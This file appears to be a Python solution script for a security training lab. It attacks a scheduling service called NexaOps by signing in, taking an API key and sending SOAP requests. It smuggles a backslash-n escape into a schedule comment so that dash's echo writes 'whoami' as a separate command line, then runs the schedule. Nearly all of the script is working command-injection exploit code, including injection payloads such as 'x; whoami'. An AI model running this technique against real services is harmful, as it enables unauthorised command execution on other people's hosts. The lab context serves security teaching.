#!/usr/bin/env python3
"""Lab 49 solution: a schedule comment that dash's echo rewrites (\\n becomes a command line).

Signs in as marcus.chen, copies the API key from My account and calls the AgentSchedules SOAP service with a
WS-Security UsernameToken. It fingerprints the writer with a comment holding \\t (PreviewSchedule shows a real tab),
then adds a schedule whose comment is "requested by ops\\nwhoami" - backslash and n, no line break - and runs it once:
the line dash's echo wrote, whoami, runs. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:schedules:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
FINGERPRINT = "probe a\\tb"                       # backslash and t
COMMENT = "requested by ops\\nwhoami"             # backslash and n


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def soap(self, operation, **fields):
        """Calls an operation with plain-text fields. Returns (response element, None) or (None, fault text)."""
        body = "".join(f"<{name}>{escape(text)}</{name}>" for name, text in fields.items())
        envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}">'
                    f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                    f'<wsse:Password Type="PasswordText">{self.key}</wsse:Password></wsse:UsernameToken>'
                    f"</wsse:Security></soapenv:Header><soapenv:Body><t:{operation}>{body}</t:{operation}>"
                    f"</soapenv:Body></soapenv:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/AgentSchedules", data=envelope.encode(), method="POST",
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                reply = response.read()
        except urllib.error.HTTPError as exc:
            reply = exc.read()
        root = ET.fromstring(reply)
        fault = root.find(f".//{{{SOAP11}}}Fault")
        if fault is not None:
            return None, fault.findtext("faultstring", "")
        return root.find(f"{{{SOAP11}}}Body")[0], None


def lines(element, name):
    return [item.text or "" for item in element.find(name)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    checks, fault = nx.soap("ListChecks")
    if fault:
        fail(f"ListChecks: {fault}")
    check = checks.find("checks")[0].findtext("name")
    print(f"[+] checks: {[item.findtext('name') for item in checks.find('checks')]}, using {check}")

    # 1. The comment rules, from the fault: no quotes, no shell characters, one line - backslashes are allowed.
    _, fault = nx.soap("AddScheduledCheck", name="ops-probe", check=check, comment="x; whoami")
    print(f"[+] comment 'x; whoami' -> {fault}")

    # 2. Fingerprint the writer: does a backslash escape survive, or does something decode it?
    _, fault = nx.soap("AddScheduledCheck", name="ops-probe", check=check, comment=FINGERPRINT)
    if fault:
        fail(f"AddScheduledCheck was refused: {fault}")
    preview, fault = nx.soap("PreviewSchedule", name="ops-probe")
    if fault:
        fail(f"PreviewSchedule: {fault}")
    written = lines(preview, "lines")
    print(f"[+] comment {FINGERPRINT!r} was written as {written[1]!r}")
    if "\t" not in written[1]:
        fail("the agent writes the comment literally: no backslash escape is decoded")

    # 3. dash's echo decodes \n too: the comment ends its line and whoami becomes the schedule's next line.
    added, fault = nx.soap("AddScheduledCheck", name="ops-review", check=check, comment=COMMENT)
    if fault:
        fail(f"AddScheduledCheck was refused: {fault}")
    preview, fault = nx.soap("PreviewSchedule", name="ops-review")
    if fault:
        fail(f"PreviewSchedule: {fault}")
    written = lines(preview, "lines")
    print(f"[+] ops-review ({added.findtext('lines')} lines):")
    for line in written:
        print(f"    {line}")
    if "whoami" not in written:
        fail("whoami is not a line of its own")

    # 4. Run the schedule once, as cron would.
    ran, fault = nx.soap("RunScheduledCheck", name="ops-review")
    if fault:
        fail(f"RunScheduledCheck was refused: {fault}")
    output = lines(ran, "output")
    print(f"[+] RunScheduledCheck ops-review -> exit {ran.findtext('exitCode')}:")
    for line in output:
        print(f"    {line}")
    if "svc-agent" not in output:
        fail("whoami did not run")
    print("[+] whoami ran on cron-agent-01 from a schedule comment — lab solved")


if __name__ == "__main__":
    main()
